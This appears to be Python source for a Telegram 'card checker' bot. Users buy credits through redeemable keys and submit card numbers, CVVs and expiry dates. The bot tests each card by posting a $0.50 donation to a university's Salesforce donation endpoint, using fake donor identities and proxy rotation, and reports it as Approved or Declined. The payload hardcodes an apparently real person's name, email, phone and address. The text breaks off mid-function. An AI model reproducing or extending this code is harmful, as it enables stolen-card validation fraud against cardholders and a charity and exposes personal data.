CHAT_EXECUTOR = ThreadPoolExecutor(max_workers=16, thread_name_prefix="ChatReply")
USER_PROCESSING: Dict[int, float] = {}
DEBOUNCE_DELAY = 1.25
REDEEM_LOCK = threading.Lock()



logger.info("Bot initialized with token ending in: ...%s", BOT_TOKEN[-8:])


PREMIUM_EMOJI_IDS: Dict[str, str] = {
    "✅": "6023660820544623088",   # ✨ Multi Sparkles / Celebration
    "🔥": "5999340396432333728",   # 🔥 Purple Flame Heart
    "❌": "6037570896766438989",   # 💀 White Skull (Dark Glow)
    "⚡": "6026367225466720832",   # ⚡ Yellow Lightning Bolt
    "💳": "5971944878815317190",   # 💫 Floating Color Dots
    "💠": "5971837723676249096",   # 🌀 Neon Circle Rings
    "📝": "6023660820544623088",   # ✨
    "🌐": "6026367225466720832",   # ⚡
    "🎯": "5974235702701853774",   # 🟠🟡🟢 Triple Ring Loader
    "🤖": "6057466460886799210",   # 😼 Dark Cat Face
    "🤵": "4949560993840629085",   # 🧠 Golden Maze
    "💰": "5971944878815317190",   # 💫
    "⏸️": "6001440193058444284",   # ⚙️ Arc Reactor
    "▶️": "6285315214673975495",   # ➡️ Neon Arrow Right
    "🛑": "5420323339723881652",   # ⚠️ Red Warning Triangle
    "📊": "5971837723676249096",   # 🌀
    "📦": "6066395745139824604",   # 🎀 Neon Pink Bow
    "📋": "5974235702701853774",   # Triple Ring
    "🔄": "5971837723676249096",   # 🌀 Neon Circle Rings
    "⏳": "5971837723676249096",   # 🌀
    "🚀": "6282977077427702833",   # 🎉 Color Confetti
    "⚠️": "5420323339723881652",   # ⚠️ Red Warning Triangle
    "💎": "6023660820544623088",   # ✨
}


def build_custom_emoji_entities(text: str) -> List[Dict[str, Any]]:
    """Builds Telegram UTF-16 offset/length entities for matched PREMIUM_EMOJI_IDS keys."""
    if not text:
        return []
    # Match longer keys first (e.g., "⚠️", "⏸️", "▶️") before single-codepoint emojis
    keys = sorted(PREMIUM_EMOJI_IDS.keys(), key=len, reverse=True)
    pattern = re.compile("|".join(re.escape(k) for k in keys))

    # Precompute UTF-16 code unit length for each Python char index
    utf16_offsets: List[int] = [0] * (len(text) + 1)
    for idx, ch in enumerate(text):
        code_units = len(ch.encode("utf-16-le")) // 2
        utf16_offsets[idx + 1] = utf16_offsets[idx] + code_units

    entities: List[Dict[str, Any]] = []
    for match in pattern.finditer(text):
        matched_str = match.group(0)
        emoji_id = PREMIUM_EMOJI_IDS.get(matched_str)
        if not emoji_id:
            continue
        start_idx, end_idx = match.span()
        entities.append({
            "type": "custom_emoji",
            "offset": utf16_offsets[start_idx],
            "length": utf16_offsets[end_idx] - utf16_offsets[start_idx],
            "custom_emoji_id": emoji_id,
        })
    return entities

# ============================================================================
# RATE LIMITING
# ============================================================================
def can_execute_command(user_id: int) -> bool:
    now = time.time()
    last_time = USER_PROCESSING.get(user_id, 0.0)
    if now - last_time < DEBOUNCE_DELAY:
        return False
    USER_PROCESSING[user_id] = now
    return True


def mark_user_done(user_id: int) -> None:
    USER_PROCESSING.pop(user_id, None)

# ============================================================================
# CLOUDFLARE R2 SYNC & /FILES BROWSER ENGINE
# ============================================================================
def _rel_key_for_local_path(fpath: Path) -> str:
    resolved = fpath.resolve()
    base = WRITABLE_ROOT.resolve()
    if resolved == ROOT_DIR.resolve() / "bins.txt":
        return "bins.txt"
    if resolved == (DATA_DIR / "bins.txt").resolve():
        return "bins.txt"
    if base in resolved.parents:
        return resolved.relative_to(base).as_posix()
    return f"data/{fpath.name}"


def _push_local_file_to_r2(fpath: Path) -> bool:
    if not fpath.exists() or not fpath.is_file():
        return False
    return r2_write_bytes(_rel_key_for_local_path(fpath), fpath.read_bytes(), dest_local=fpath)


def clear_and_reload_r2_db() -> str:
    """Clears local cache files and reloads fresh objects from Cloudflare R2 (<bucket>/bot_db/...)."""
    start_ts = time.perf_counter()
    now_str = datetime.datetime.now(NY_TZ).strftime("%Y-%m-%d %H:%M:%S %Z")
    removed_count = 0

    for folder in (DATA_DIR, CONFIG_DIR):
        if folder.exists():
            for p in folder.rglob("*"):
                if p.is_file() or p.is_symlink():
                    try:
                        p.unlink(missing_ok=True)
                        removed_count += 1
                    except Exception:
                        pass

    count, synced_keys = sync_r2_database_on_startup()
    for hook_name in ("sync_registered_users_credits",):
        hook_fn = globals().get(hook_name)
        if callable(hook_fn):
            try:
                hook_fn()
            except Exception:
                pass

    elapsed = round(time.perf_counter() - start_ts, 2)
    return (
        f"☁️ R2 DATABASE RELOAD REPORT\n"
        f"🕒 Time: {now_str} ({elapsed}s)\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n"
        f"• Local Cache Items Cleared: {removed_count}\n"
        f"• R2 Objects Synced ({count}): {', '.join(synced_keys) if synced_keys else 'None'}"
    )


  


def _resolve_safe_bot_path(rel_path: str) -> Optional[Path]:
    """Resolves a relative path safely inside WRITABLE_ROOT without path traversal."""
    base = WRITABLE_ROOT.resolve()
    candidate = (base / rel_path.lstrip("/")).resolve()
    if candidate == base or base in candidate.parents:
        return candidate
    return None


def _build_files_browser_view(rel_dir: str = "") -> Tuple[str, Dict[str, Any]]:
    target_dir = _resolve_safe_bot_path(rel_dir) or WRITABLE_ROOT.resolve()
    if not target_dir.exists() or not target_dir.is_dir():
        target_dir = WRITABLE_ROOT.resolve()
        rel_dir = ""

    rel_display = "/" if not rel_dir else f"/{rel_dir.strip('/')}"
    entries = sorted(target_dir.iterdir(), key=lambda p: (not p.is_dir(), p.name.lower()))

    rows: List[List[Dict[str, str]]] = []
    for entry in entries:
        child_rel = entry.relative_to(WRITABLE_ROOT.resolve()).as_posix()
        if entry.is_dir():
            rows.append([{"text": f"📁 {entry.name}/", "callback_data": f"fm:dir:{child_rel}"}])
        else:
            size_kb = max(1, entry.stat().st_size // 1024)
            rows.append([{"text": f"📄 {entry.name} ({size_kb} KB)", "callback_data": f"fm:file:{child_rel}"}])

    nav_row: List[Dict[str, str]] = []
    if rel_dir.strip("/"):
        parent_rel = Path(rel_dir.strip("/")).parent.as_posix()
        if parent_rel == ".":
            parent_rel = ""
        nav_row.append({"text": "⬅️ Back", "callback_data": f"fm:dir:{parent_rel}"})
    nav_row.append({"text": "☁️ Sync R2 Now", "callback_data": "fm:syncdb"})
    rows.append(nav_row)

    if not rel_dir.strip("/"):
        rows.append([{"text": "📦 Download ZIP (All Files)", "callback_data": "fm:zip"}])

    header = (
        f"🗂 BOT FILE MANAGER (Cloudflare R2 Cache)\n"
        f"📍 Current Folder: `{rel_display}`\n"
        f"📦 Items: `{len(entries)}`\n\n"
        f"Tap a folder to open or a file to manage it:"
    )
    return header, {"inline_keyboard": rows}


def _build_file_action_view(rel_file: str) -> Tuple[str, Dict[str, Any]]:
    fpath = _resolve_safe_bot_path(rel_file)
    if not fpath or not fpath.exists() or not fpath.is_file():
        return _build_files_browser_view("")

    parent_rel = fpath.parent.relative_to(WRITABLE_ROOT.resolve()).as_posix()
    if parent_rel == ".":
        parent_rel = ""
    size_bytes = fpath.stat().st_size
    modified = datetime.datetime.fromtimestamp(fpath.stat().st_mtime, NY_TZ).strftime("%Y-%m-%d %I:%M %p %Z")

    text = (
        f"📄 FILE OPTIONS\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n"
        f"• Name: `{fpath.name}`\n"
        f"• Folder: `/{parent_rel}`\n"
        f"• Size: `{size_bytes} bytes`\n"
        f"• Updated: `{modified}`"
    )
    keyboard = {
        "inline_keyboard": [
            [
                {"text": "⬇️ Download", "callback_data": f"fm:dl:{rel_file}"},
                {"text": "🔄 Replace", "callback_data": f"fm:rep:{rel_file}"},
            ],
            [
                {"text": "⬆️ Upload New File", "callback_data": f"fm:up:{parent_rel}"},
                {"text": "🗑️ Delete", "callback_data": f"fm:del:{rel_file}"},
            ],
            [
                {"text": "⬅️ Back to Folder", "callback_data": f"fm:dir:{parent_rel}"},
            ],
        ]
    }
    return text, keyboard


def _send_directory_zip(chat_id: int) -> None:
    buf = io.BytesIO()
    base = WRITABLE_ROOT.resolve()
    count = 0
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        for p in sorted(base.rglob("*")):
            if p.is_file():
                zf.write(p, arcname=p.relative_to(base).as_posix())
                count += 1
    buf.seek(0)
    stamp = datetime.datetime.now(NY_TZ).strftime("%Y%m%d_%H%M")
    BOT_SESSION.post(
        f"{API_URL}/sendDocument",
        data={"chat_id": chat_id, "caption": f"📦 Full Bot Directory Archive ({count} files)"},
        files={"document": (f"bot_directory_{stamp}.zip", buf)},
        timeout=30,
    )

# ============================================================================
# CONFIG MANAGEMENT
# ============================================================================
def load_api_config() -> dict:
    try:
        raw_txt = r2_read_text("config/bot2_api_links.txt", fallback_local=API_LINKS_FILE)
        if raw_txt:
            config: Dict[str, str] = {}
            for line in raw_txt.splitlines():
                line = line.strip()
                if "=" in line and not line.startswith("#"):
                    k, v = line.split("=", 1)
                    config[k.strip().upper()] = v.strip()
            if config:
                return config
        config_path = CONFIG_DIR / "bot2_api_links.txt"
        if not config_path.exists():
            config_path = ROOT_DIR / "config" / "bot2_api_links.txt"
        if not config_path.exists():
            config_path = Path("bot2_config.json")
        if config_path.exists():
            if config_path.suffix == ".json":
                with open(config_path, "r", encoding="utf-8") as f:
                    data = json.load(f)
                    if isinstance(data, dict):
                        return {str(k).strip().upper(): str(v).strip() for k, v in data.items()}
            else:
                config = {}
                with open(config_path, "r", encoding="utf-8") as f:
                    for line in f:
                        line = line.strip()
                        if "=" in line:
                            k, v = line.split("=", 1)
                            config[k.strip().upper()] = v.strip()
                return config
    except Exception as exc:
        logger.error("Failed to load configuration file: %s", exc)

    # Fallback default configuration
    return {
        "BASE_URL": "https://giving.morehouse.edu/s/give-now",
        "CHECKOUT_URL": "https://giving.morehouse.edu/s/give-now",
        "AURA_URL": "https://giving.morehouse.edu/s/sfsites/aura",
        "USER_AGENT": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36",
    }




def get_nested_value(payload: Any, path: str) -> Any:
    current = payload
    for part in path.split("."):
        if isinstance(current, dict) and part in current:
            current = current[part]
        else:
            return None
    return current


def extract_message(response: requests.Response) -> str:
    try:
        payload = response.json() if hasattr(response, "json") else None
        if payload is None:
            payload = json.loads(response.text)

        if isinstance(payload, dict) and isinstance(payload.get("actions"), list) and payload["actions"]:
            first_action = payload["actions"][0] if isinstance(payload["actions"][0], dict) else {}
            err_list = first_action.get("error") or []
            if err_list and isinstance(err_list[0], dict) and err_list[0].get("message"):
                return str(err_list[0]["message"])
            ret_val = first_action.get("returnValue")
            if isinstance(ret_val, dict):
                for k in ("message", "errorMessage", "statusMessage", "status"):
                    if ret_val.get(k):
                        return str(ret_val[k])
            elif ret_val is not None:
                return str(ret_val)

        config = load_api_response_config()
        paths = config.get("message_paths", ["data.error.message", "message", "error.message", "detail"])

        for path in paths:
            val = get_nested_value(payload, path)
            if val and isinstance(val, str):
                return val

        def find_msg(obj):
            if isinstance(obj, dict):
                if "message" in obj and isinstance(obj["message"], str):
                    return obj["message"]
                for v in obj.values():
                    res = find_msg(v)
                    if res:
                        return res
            elif isinstance(obj, list):
                for item in obj:
                    res = find_msg(item)
                    if res:
                        return res
            return None

        msg = find_msg(payload)
        if msg:
            return msg

        return "Declined"
    except Exception:
        match = re.search(r'"message"\s*:\s*"(.*?)"', getattr(response, "text", ""))
        if match:
            return match.group(1)
        return "Declined"
    
 
# ============================================================================
# USER MANAGEMENT
# ============================================================================
def load_registered_users() -> Set[int]:
    try:
        raw = r2_read_text("data/registered_users.txt", fallback_local=REGISTERED_USERS_FILE)
        if not raw:
            return set()
        users: Set[int] = set()
        for line in raw.splitlines():
            line = line.strip()
            if line.isdigit():
                users.add(int(line))
        return users
    except Exception as exc:
        logger.error("Failed to load registered users: %s", exc)
        return set()


def save_registered_users(users: Set[int]) -> None:
    try:
        text = "\n".join(str(uid) for uid in sorted(users)) + "\n"
        r2_write_text("data/registered_users.txt", text, dest_local=REGISTERED_USERS_FILE)
    except Exception as exc:
        logger.error("Failed to save registered users: %s", exc)


def register_user(user_id: int, username: str = "Unknown") -> str:
    users = load_registered_users()
    if user_id in users:
        return "✅ You are already registered."
    users.add(user_id)
    save_registered_users(users)

    credits = load_credits()
    initial_bal = 20
    credits[user_id] = credits.get(user_id, initial_bal)
    save_credits(credits)

    clean_user = f"@{username.lstrip('@')}" if username and username != "Unknown" else "@none"
    users_map = {uid: {"username": clean_user if uid == user_id else ""} for uid in users}
    on_new_user_registered(user_id, clean_user, users_map, {})
    update_and_pin_users_group_list()

    return "✅ Registered successfully with 20 initial credits."


  

def load_redemption_history() -> Dict[str, List[float]]:
    try:
        data = r2_read_json("data/redemption_history.json", fallback_local=REDEMPTION_HISTORY_FILE)
        return data if isinstance(data, dict) else {}
    except Exception as exc:
        logger.error("Failed to load redemption history: %s", exc)
        return {}


def save_redemption_history(history: Dict[str, List[float]]) -> None:
    try:
        r2_write_json("data/redemption_history.json", history, dest_local=REDEMPTION_HISTORY_FILE)
    except Exception as exc:
        logger.error("Failed to save redemption history: %s", exc)


def load_keys() -> Dict[str, Dict[str, Any]]:
    try:
        data = r2_read_json("data/keys.json", fallback_local=KEYS_FILE)
        return data if isinstance(data, dict) else {}
    except Exception as exc:
        logger.error("Failed to load keys: %s", exc)
        return {}


def save_keys(keys: Dict[str, Dict[str, Any]]) -> None:
    try:
        r2_write_json("data/keys.json", keys, dest_local=KEYS_FILE)
    except Exception as exc:
        logger.error("Failed to save keys: %s", exc)


def get_balance(user_id: int) -> int:
    with CREDITS_LOCK:
        credits = load_credits()
        uid = int(user_id)
        if uid not in credits:
            credits[uid] = 20
            save_credits(credits)
        return credits[uid]


def spend_credits(user_id: int, amount: int = 2) -> bool:
    with CREDITS_LOCK:
        credits = load_credits()
        uid = int(user_id)
        current = credits.get(uid, 20)
        if current < amount:
            return False
        credits[uid] = current - amount
        save_credits(credits)
        return True



CREDITS_LOCK = threading.RLock()


def load_credits() -> Dict[int, int]:
    with CREDITS_LOCK:
        try:
            raw = r2_read_json("data/credits.json", fallback_local=CREDITS_FILE)
            if not isinstance(raw, dict):
                return {}
            cleaned: Dict[int, int] = {}
            for k, v in raw.items():
                try:
                    if str(k).isdigit():
                        cleaned[int(k)] = int(v)
                except (ValueError, TypeError):
                    continue
            return cleaned
        except Exception as exc:
            logger.error("Failed to load credits: %s", exc)
            return {}


def save_credits(credits: Dict[int, int]) -> None:
    with CREDITS_LOCK:
        try:
            # 🛡️ SAFETY GUARD: Prevent saving an empty dict if file already exists with data
            if not credits and CREDITS_FILE.exists() and CREDITS_FILE.stat().st_size > 5:
                logger.error("[Critical Security] Blocked attempt to overwrite credits.json with empty data!")
                return

            normalized = {str(k): int(v) for k, v in credits.items() if str(k).isdigit()}
            r2_write_json("data/credits.json", normalized, dest_local=CREDITS_FILE)
        except Exception as exc:
            logger.error("Failed to save credits: %s", exc)


def sync_registered_users_credits() -> None:
    """Ensures every user in registered_users.txt has an official entry in credits.json."""
    with CREDITS_LOCK:
        registered = load_registered_users()
        credits = load_credits()
        updated = False
        for uid in registered:
            if uid not in credits:
                credits[uid] = 20
                updated = True
        if updated:
            save_credits(credits)
            logger.info("[CreditSync] Synchronized registered users with credits.json.")

# ==============================================================================
# UPDATED STRICT MULTI-USE KEY GENERATION & REDEMPTION SYSTEM
# ==============================================================================

def generate_unique_key() -> str:
    import uuid
    raw = uuid.uuid4().hex.upper()
    return f"NICOTINE-{raw[:4]}-{raw[4:8]}-{raw[8:12]}"


def redeem_key(user_id: int, username: str, key: str) -> str:
    with REDEEM_LOCK, CREDITS_LOCK:
        keys = load_keys()
        data = keys.get(key)
        
        if not data:
            return "⚠️ Invalid key."
        
        status = data.get("status", "active")
        if status == "locked":
            return "⚠️ This key has been strictly **locked** by an administrator."
        if status == "expired" or data.get("used"):
            return "⚠️ This key has already reached its maximum redemption limit and is expired."

        max_uses = int(data.get("max_uses", 1))
        used_count = int(data.get("used_count", 0))
        redeemed_by_list = data.get("redeemed_by", [])

        uid = int(user_id)
        already_redeemed = any(int(r.get("user_id", 0)) == uid for r in redeemed_by_list)
        if already_redeemed:
            return "⚠️ **Strict Lock Triggered:** You have already redeemed this key!"

        if used_count >= max_uses:
            data["status"] = "expired"
            save_keys(keys)
            return "❌ This key has reached its maximum redemption limit."

        now = time.time()
        day_in_seconds = 86400  # 24 hours
        history = load_redemption_history()
        user_key = str(uid)

        user_timestamps = history.get(user_key, [])
        valid_timestamps = [t for t in user_timestamps if now - t < day_in_seconds]

        if len(valid_timestamps) >= 2:
            oldest_t = min(valid_timestamps)
            time_left = int((day_in_seconds - (now - oldest_t)) / 60)
            hours_left = time_left // 60
            mins_left = time_left % 60
            return f"⚠️ **Rate Limit Exceeded:** You can only redeem 2 keys every 24 hours. Try again in `{hours_left}h {mins_left}m`."

        credits = load_credits()
        before_balance = credits.get(uid, 20)
        credits_to_add = int(data.get("credits", 0))
        
        updated_balance = before_balance + credits_to_add
        credits[uid] = updated_balance
        save_credits(credits)

        data["used_count"] = used_count + 1
        redeemed_by_list.append({
            "user_id": uid, 
            "username": username, 
            "redeemed_at": int(now)
        })
        data["redeemed_by"] = redeemed_by_list

        if data["used_count"] >= max_uses:
            data["status"] = "expired"
            data["used"] = True

        save_keys(keys)

        valid_timestamps.append(now)
        history[user_key] = valid_timestamps
        save_redemption_history(history)

    notify_key_redeemed(username, credits_to_add, before_balance, updated_balance)
    update_and_pin_users_group_list()

    try:
        prev_log = r2_read_text("data/redeem_log.txt", fallback_local=REDEEM_LOG_FILE) or ""
        new_log = prev_log + f"{int(now)} | {key} | {uid} | {username} | {credits_to_add}\n"
        r2_write_text("data/redeem_log.txt", new_log, dest_local=REDEEM_LOG_FILE)
    except Exception as exc:
        logger.error("Failed to log redemption: %s", exc)

    return f" 🎉 KEY REDEEMED \n\n **Look at you stacking that bag**\n REDEEMED: `{credits_to_add}` credits.\n\n Balance: `{updated_balance}` \n\n 💳 Now go fuck some gateways harder! "

# ============================================================================
# BACKEND FLOW (from the supplied snippet)
# ============================================================================


def parseX(data: str, start: str, end: str) -> str:
    try:
        star = data.index(start) + len(start)
        last = data.index(end, star)
        return data[star:last]
    except ValueError:
        return ""



# ============================================================================
# OPTIMIZED BACKEND LOGIC WITH COOKIE POOL, NONCE TTL & THREADING
# ============================================================================




def run_automated_process(card_num: str, card_cvv: str, card_yy: str, card_mm: str, proxies: Optional[Dict[str, str]] = None) -> str:
    config = load_api_config()

    page_url = config.get("CHECKOUT_URL", DEFAULT_CONFIG["CHECKOUT_URL"]).rstrip("/")
    aura_url = config.get("AURA_URL", DEFAULT_CONFIG["AURA_URL"]).rstrip("/")
    user_agent = config.get(
        "USER_AGENT",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36",
    )

    card_mm_fmt = str(card_mm).zfill(2)
    yy_digits = re.sub(r"\D", "", str(card_yy))
    card_yy_4 = f"20{yy_digits}" if len(yy_digits) == 2 else yy_digits

    params = {
        "r": "8",
        "aura.ApexAction.execute": "1",
    }

    headers_get = {
        "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
        "accept-language": "en-US,en;q=0.9",
        "cache-control": "no-cache",
        "pragma": "no-cache",
        "referer": page_url,
        "upgrade-insecure-requests": "1",
        "user-agent": user_agent,
    }

    headers_post = {
        "accept": "*/*",
        "accept-language": "en-US,en;q=0.9",
        "cache-control": "no-cache",
        "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
        "origin": "https://giving.morehouse.edu",
        "pragma": "no-cache",
        "referer": page_url,
        "user-agent": user_agent,
        "x-sfdc-lds-endpoints": "ApexActionController.execute:PORTAL_DonationController.submitDonation",
        "x-sfdc-page-scope-id": "b81fc2ac-c740-4f99-829c-0621e1363b4d",
        "x-sfdc-request-id": "162564000000337c15",
    }

    message_payload = {
        "actions": [
            {
                "id": "90;a",
                "descriptor": "aura://ApexActionController/ACTION$execute",
                "callingDescriptor": "UNKNOWN",
                "params": {
                    "namespace": "",
                    "classname": "PORTAL_DonationController",
                    "method": "submitDonation",
                    "params": {
                        "params": {
                            "firstName": "Harry",
                            "middleName": "",
                            "lastName": "hazard",
                            "prefix": "",
                            "suffix": "",
                            "degreeYear": "2007",
                            "orgName": "",
                            "email": "hazardbr6@gmail.com",
                            "emailType": "",
                            "phone": "8136163501",
                            "phoneType": "",
                            "country": "",
                            "address": "8706 E Broadway Ave",
                            "address2": "",
                            "addressType": "",
                            "city": "Tampa",
                            "state": "FL",
                            "zip": "33619",
                            "userType": "INDIVIDUAL",
                            "recurring": "ONE-TIME",
                            "frequency": None,
                            "numInstallments": None,
                            "recurringStartDate": None,
                            "hasTribute": False,
                            "isPledge": False,
                            "isAnonymous": True,
                            "tributeName": "",
                            "tributeType": "",
                            "comments": "",
                            "totalAmount": "0.5",
                            "designations": [
                                {
                                    "Amount": 0.5,
                                    "DesignationRec": {
                                        "Id": "a2V3j0000065pxsEAA",
                                        "ucinn_ascendv2__External_System_ID__c": "100-990-5302-99",
                                        "ucinn_ascendv2__Acknowledgement_Description__c": "Fund for Morehouse (Area of Greatest Need)",
                                    },
                                }
                            ],
                            "defaultAppeal": "FY21-UOD-PrimaryForm",
                            "paymentMethodType": "Credit Card",
                            "amount": 0.5,
                            "chargeAmount": 0.5,
                            "paymentWrapperRec": {
                                "serviceChargeAmount": 0.5,
                                "serviceCreditCardNumber": f" {card_num}",
                                "serviceCreditCardExpMonth": card_mm_fmt,
                                "serviceCreditCardExpYear": card_yy_4,
                                "serviceCreditCardAuthCode": card_cvv,
                                "serviceName": "jamal eler",
                                "serviceEmailAddress": "hazardbr6@gmail.com",
                                "serviceBillingAddressLine1": "8706 E Broadway Ave",
                                "serviceBillingAddressLine2": "",
                                "serviceBillingAddressCity": "Tampa",
                                "serviceBillingAddressState": "FL",
                                "serviceBillingAddressZip": "33619",
                                "serviceBillingAddressCountry": "",
                            },
                        }
                    },
                    "cacheable": False,
                    "isContinuation": False,
                },
            }
        ]
    }

    aura_context = {
        "mode": "PROD",
        "fwuid": "ZjkyMTR4bndvTWpXNFdfN1kxVEkxd2tVMjdnTGFERUU2S3FfSVdrcU92bkExNS4zLjE2MDEx",
        "app": "siteforce:communityApp",
        "loaded": {
            "APPLICATION@markup://siteforce:communityApp": "1919_p_UNHwnUfNHtXRD9ejXneg"
        },
        "dn": [],
        "globals": {},
        "uad": True,
    }

    donor = _generate_random_donor_profile()
    active_email = _resolve_donor_email(donor)

    logger.info(
        "[AutomatedProcess] Card %s | Donor: %s <%s> | %s, %s %s %s",
        card_num,
        donor["full_name"],
        donor["email"],
        donor["address"],
        donor["city"],
        donor["state"],
        donor["zip"],
    )

    message_payload["actions"][0]["params"]["params"]["params"].update({
        "firstName": donor["first_name"],
        "middleName": "",
        "lastName": donor["last_name"],
        "email": active_email,
        "phone": donor["phone"],
        "address": donor["address"],
        "city": donor["city"],
        "state": donor["state"],
        "zip": donor["zip"],
    })
    message_payload["actions"][0]["params"]["params"]["params"]["paymentWrapperRec"].update({
        "serviceName": donor["full_name"],
        "serviceEmailAddress": active_email,
        "serviceBillingAddressLine1": donor["address"],
        "serviceBillingAddressCity": donor["city"],
        "serviceBillingAddressState": donor["state"],
        "serviceBillingAddressZip": donor["zip"],
    })

    tried_proxies: set = set()
    raw_init_proxy = (proxies or {}).get("http") or (proxies or {}).get("https")
    initial_proxy = PROXY_MANAGER.parse_proxy(raw_init_proxy) if raw_init_proxy else None
    last_result = "Declined | No HTTP proxy attempts made"

    for attempt in range(1, MAX_PROXY_RETRIES + 1):
        chosen_proxy = initial_proxy if (attempt == 1 and initial_proxy) else PROXY_MANAGER.get_next_proxy(exclude=tried_proxies)
        if chosen_proxy and not chosen_proxy.startswith("http://"):
            tried_proxies.add(chosen_proxy)
            continue
        if chosen_proxy:
            tried_proxies.add(chosen_proxy)
            _pace_proxy_connection()
        active_proxy_dict = PROXY_MANAGER.to_requests_dict(chosen_proxy) if chosen_proxy else None

        logger.info("[AutomatedProcess] Card %s | Attempt %d/%d | Proxy: %s", card_num, attempt, MAX_PROXY_RETRIES, chosen_proxy or "DIRECT")
        session = _get_reusable_session(chosen_proxy)

        try:
            cached_fwuid, cached_app_ver = _get_aura_page_meta(
                page_url=page_url,
                session=session,
                headers_get=headers_get,
                proxies=active_proxy_dict,
                force_refresh=(attempt > 1),
            )
            if cached_fwuid:
                aura_context["fwuid"] = cached_fwuid
            if cached_app_ver:
                aura_context["loaded"]["APPLICATION@markup://siteforce:communityApp"] = cached_app_ver

            form_data = {
                "message": json.dumps(message_payload, separators=(",", ":")),
                "aura.context": json.dumps(aura_context, separators=(",", ":")),
                "aura.pageURI": "/s/give-now",
                "aura.token": "null",
            }

            response_post = auto_request(
                aura_url,
                method="POST",
                headers=headers_post,
                params=params,
                data=form_data,
                timeout=(CONNECT_TIMEOUT, MCHK_POST_READ_TIMEOUT),
                session=session,
                proxies=active_proxy_dict,
            )
            raw_text = (response_post.text or "").strip()

            if response_post.status_code in (403, 407, 501, 502, 503, 504):
                err_str = f"Declined | Connection Error: HTTP {response_post.status_code}"
                last_result = err_str
                PROXY_MANAGER.record_failure(chosen_proxy, err_str)
                time.sleep(min(0.1 * attempt, PROXY_RETRY_BACKOFF_CAP))
                continue

            low_raw = raw_text.lower()
            is_html_trap = (
                "<html" in low_raw
                or "<!doctype html" in low_raw
                or "device webserver" in low_raw
                or "cloudflare" in low_raw
            )
            is_cgi_env_dump = (
                "remote_addr" in low_raw
                and ("request_method" in low_raw or "request_uri" in low_raw)
            )

            if is_html_trap or is_cgi_env_dump:
                msg = (
                    "Connection Error: CGI/Env dump response"
                    if is_cgi_env_dump
                    else f"Connection Error: HTML/Trap response (HTTP {response_post.status_code})"
                )
                PROXY_MANAGER.record_failure(chosen_proxy, msg)
                last_result = f"Declined | {msg}"
                logger.warning(
                    "[AutomatedProcess] Card %s | Attempt %d/%d %s on %s -> Retrying...",
                    card_num,
                    attempt,
                    MAX_PROXY_RETRIES,
                    msg,
                    chosen_proxy or "DIRECT",
                )
                time.sleep(min(0.15 * attempt, PROXY_RETRY_BACKOFF_CAP))
                continue

            is_success, msg, _ = _evaluate_aura_raw_response(raw_text)
            final_result_str = f"{'Approved' if is_success else 'Declined'} | {msg}"
            if (not is_success) and is_proxy_or_network_failure(final_result_str):
                last_result = final_result_str
                PROXY_MANAGER.record_failure(chosen_proxy, final_result_str)
                logger.warning(
                    "[AutomatedProcess] Card %s | Attempt %d/%d proxy/network error on %s (%s) -> Retrying...",
                    card_num,
                    attempt,
                    MAX_PROXY_RETRIES,
                    chosen_proxy or "DIRECT",
                    final_result_str,
                )
                time.sleep(min(0.15 * attempt, PROXY_RETRY_BACKOFF_CAP))
                continue

            PROXY_MANAGER.record_success(chosen_proxy)
            return f"{final_result_str} | ProxyUsed={chosen_proxy or 'DIRECT'}"

        except Exception as exc:
            err_str = f"Declined | Connection Error: {str(exc)}"
            last_result = err_str
            PROXY_MANAGER.record_failure(chosen_proxy, err_str)
            logger.warning("[AutomatedProcess] Card %s | Attempt %d/%d exception on proxy %s: %s -> Retrying...", card_num, attempt, MAX_PROXY_RETRIES, chosen_proxy or "DIRECT", exc)
            time.sleep(min(0.15 * attempt, PROXY_RETRY_BACKOFF_CAP))

    logger.error("[AutomatedProcess] Card %s exhausted all %d proxy retries. Final error: %s", card_num, MAX_PROXY_RETRIES, last_result)

    if tried_proxies:
        logger.info("[AutomatedProcess] Card %s | Trying DIRECT fallback after proxy failures...", card_num)
        direct_session = _get_reusable_session(None)
        try:
            cached_fwuid = _get_cached_fwuid(
                page_url=page_url,
                session=direct_session,
                headers_get=headers_get,
                proxies=None,
                force_refresh=True,
            )
            if cached_fwuid:
                aura_context["fwuid"] = cached_fwuid

            form_data = {
                "message": json.dumps(message_payload, separators=(",", ":")),
                "aura.context": json.dumps(aura_context, separators=(",", ":")),
                "aura.pageURI": "/s/give-now",
                "aura.token": "null",
            }

            response_post = auto_request(
                aura_url,
                method="POST",
                headers=headers_post,
                params=params,
                data=form_data,
                timeout=(CONNECT_TIMEOUT, READ_TIMEOUT),
                session=direct_session,
                proxies=None,
            )
            raw_text = (response_post.text or "").strip()
            is_success = False
            msg = raw_text or "Declined"

            is_success, msg, _ = _evaluate_aura_raw_response(raw_text)
            return f"{'Approved' if is_success else 'Declined'} | {msg} | ProxyUsed=DIRECT" 
        except Exception as direct_exc:
            logger.warning("[AutomatedProcess] Card %s | DIRECT fallback failed: %s", card_num, direct_exc)

    return last_result
    

DONOR_EMAIL = ""


def _resolve_donor_email(donor: Dict[str, str]) -> str:
    if isinstance(DONOR_EMAIL, str):
        cleaned = DONOR_EMAIL.strip()
        if cleaned:
            return cleaned
        return donor["email"]
    if isinstance(DONOR_EMAIL, (list, tuple, set)):
        valid = [str(item).strip() for item in DONOR_EMAIL if str(item).strip()]
        if valid:
            return random.choice(valid)
        return donor["email"]
    return donor["email"]

def _generate_random_donor_profile() -> Dict[str, str]:
    first_names = [
        "Liam", "Noah", "Oliver", "Ethan", "Lucas", "Mason", "Logan", "Caleb",
        "Emma", "Olivia", "Ava", "Sophia", "Mia", "Amelia", "Harper", "Ella",
    ]
    last_names = [
        "Carter", "Bennett", "Brooks", "Hayes", "Foster", "Sanders", "Price", "Bryant",
        "Coleman", "Jenkins", "Perry", "Powell", "Long", "Patterson", "Hughes", "Flores",
    ]
    streets = [
        "412 Oak Ridge Ln", "890 Cedar Park Dr", "1245 Maplewood Ave", "308 Sunset Blvd",
